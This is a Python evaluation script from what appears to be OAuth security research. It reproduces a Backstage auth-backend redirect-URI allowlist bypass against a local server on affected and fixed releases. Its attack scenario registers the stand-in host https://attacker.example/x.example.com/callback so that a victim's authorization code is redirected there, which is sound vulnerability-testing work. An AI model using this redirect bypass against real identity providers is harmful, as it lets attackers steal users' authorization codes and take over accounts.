"""IdP-side CVE of the Backstage auth backend as an OAuth authorization server (PREDICTIONS-IDP.md, I13):
CVE-2026-73563 / GHSA-38hq-7x33-php4, @backstage/plugin-auth-backend 0.29.1 (Backstage 1.52.1, affected) vs 0.29.2
(Backstage 1.53.0, fixed). Server: servers/backstage_as (minimal backend: auth plugin, guest provider, experimental
dynamic client registration with the allowlist pattern https://*.example.com/callback, in-memory SQLite), node_modules
in .deps/I13/<release> (exact versions of the Backstage release manifest).

Deployment adaptation (same on both releases): there is no frontend. In Backstage the consent page of the app
(<app.baseUrl>/oauth2/authorize/<session>) calls POST /api/auth/v1/sessions/<session>/approve and then navigates with
JavaScript to the redirectUrl that the auth backend returns. Here app.baseUrl is a backend plugin on the same origin
(servers/backstage_as/index.js, 'consent') that makes the same approve call for the signed-in user and answers 302 to
that redirectUrl, so that the response of the AS that carries the code is an HTTP redirect (T2) the Logger sees.

Scenarios. conforming: the legitimate Client self-registers https://app.example.com/callback (the URL the pattern is
meant to allow), the user signs in as guest and authorizes it. attack: the attacker self-registers
https://attacker.example/x.example.com/callback (the advisory's example), the victim (signed in) follows the
attacker's authorization link; if the registration is rejected the attacker has no client of its own and the link
carries the legitimate client_id with the attacker's redirect_uri.
Model: reference-oidc-idp-authz.json, registered redirect URI (C1, I1) = https://app.example.com/callback.
Usage: MSC_DEV=1 JAR=<v3 jar> UA_PORT=8105 CLIENT_PORT=8106 python3 evaluation/backstage_as_eval.py [--smoke]"""
import os, subprocess, sys, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import idp_runner as R

SLUG = 'backstage-as-73563'
PORT = 5150; AS = f'localhost:{PORT}'; BASE = f'http://{AS}/api'
NODE_BIN = os.environ.get('NODE_BIN', os.path.expanduser('~/.nvm/versions/node/v22.20.0/bin'))
PATTERN = 'https://*.example.com/callback'
REDIRECT = 'https://app.example.com/callback'
EVIL = 'https://attacker.example/x.example.com/callback'
RELEASES = ['1.52.1', '1.53.0']          # plugin-auth-backend 0.29.1 / 0.29.2


def start(rel):
    def f(d):
        R.kill_port(PORT)
        srv = os.path.join(R.ROOT, 'servers', 'backstage_as')
        env = dict(os.environ, NODE_ENV='development', PORT=str(PORT), PATTERN=PATTERN,
                   NODE_PATH=os.path.join(R.ROOT, '.deps', 'I13', rel, 'node_modules'),
                   PATH=NODE_BIN + os.pathsep + os.environ.get('PATH', ''))
        p = subprocess.Popen(['node', 'index.js', '--config', 'app-config.yaml'], cwd=srv, env=env,
                             stdout=open(os.path.join(d, 'server.log'), 'w'), stderr=subprocess.STDOUT)
        for _ in range(120):                      # ready once the auth plugin has registered its routes
            try:
                if R.requests.get(BASE + '/auth/.well-known/openid-configuration', timeout=2).status_code == 200: break
            except Exception: pass
            time.sleep(0.5)
        return p
    return f


def register(uri):
    c = R.client_session()
    r = c.post(BASE + '/auth/v1/register', json={'client_name': 'msc-idp-client', 'redirect_uris': [uri]}, timeout=30)
    return r.status_code, (r.json().get('client_id') if r.status_code == 201 else None)


def scenario(sc):
    def f():
        out = {}
        legit_status, legit_id = register(REDIRECT)
        out['register_legit'] = legit_status
        if sc == 'attack':
            st, evil_id = register(EVIL)
            out['register_attacker'] = st
            client_id, redirect = evil_id or legit_id, EVIL
        else:
            client_id, redirect = legit_id, REDIRECT
        b = R.browser(); b._own = {AS}
        # outside the model: the user signs in (guest provider) and the browser presents the Backstage token
        tok = b.get(BASE + '/auth/guest/refresh', headers={'X-Requested-With': 'XMLHttpRequest'}, timeout=30).json()['backstageIdentity']['token']
        b.headers['Authorization'] = 'Bearer ' + tok
        q = {'response_type': 'code', 'client_id': client_id, 'redirect_uri': redirect, 'state': 's-' + sc, 'scope': 'openid'}
        hops = R.follow(b, BASE + '/auth/v1/authorize?' + R.urllib.parse.urlencode(q), {'app.example.com', 'attacker.example'})
        last = hops[-1]; loc = last[2] or ''
        target = loc.split('?')[0].split('#')[0]
        summ = (f"register {out.get('register_attacker', legit_status)}; {last[0]}" + (f' -> {target}' if loc else '')
                + (' with code' if 'code=' in loc else '') + (' with error' if 'error=' in loc else ''))
        out.update({'hops': hops, 'summary': summ})
        return out
    return f


def cfg():
    return R.logger_config(SLUG, AS, {'/api/auth/v1/authorize': ['GET'], '/api/auth/v1/register': ['POST'],
                                      '/api/auth/v1/sessions/*': ['GET', 'POST'], '/api/auth/guest/refresh': ['GET'],
                                      '/api/consent/oauth2/authorize/*': ['GET']},
                           'app.example.com', {'/callback': ['GET']},
                           [{'label': 'AuthRequest', 'generic': 'Request', 'path': '/api/auth/v1/authorize'}])


if __name__ == '__main__':
    reps = 1 if '--smoke' in sys.argv else R.REPS
    names = []
    for rel in RELEASES:
        for sc in ('conforming', 'attack'):
            for k in range(1, reps + 1):
                R.run(f'{SLUG}-{rel}-{sc}-{k}', cfg(), start(rel), BASE + '/auth/.well-known/openid-configuration', scenario(sc), names)
    m = R.model(SLUG, 'reference-oidc-idp-authz.json', {'C1': [REDIRECT], 'I1': [REDIRECT], 'I4': ['openid']})
    R.summarize(SLUG, RELEASES, ['conforming', 'attack'], m, 'I1', 'attack', names)
